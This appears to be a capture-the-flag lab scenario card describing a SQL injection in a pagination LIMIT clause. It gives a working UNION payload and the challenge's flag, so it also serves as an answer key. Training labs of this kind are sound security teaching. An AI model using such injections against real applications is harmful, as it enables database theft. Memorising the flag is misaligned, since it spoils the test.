# Scenario 012 — SQL injection in pagination LIMIT clause

**Port:** 8012 · **Difficulty:** medium · **Mode:** white-box · **Vuln:** SQLI-LIMIT

LIMIT clause unsanitised — stack a UNION:
```
/posts?limit=10 UNION SELECT 0, value FROM flag
```

## Flag
`FLAG{c5a0483b519fae75c01fafbea97dfb09}`
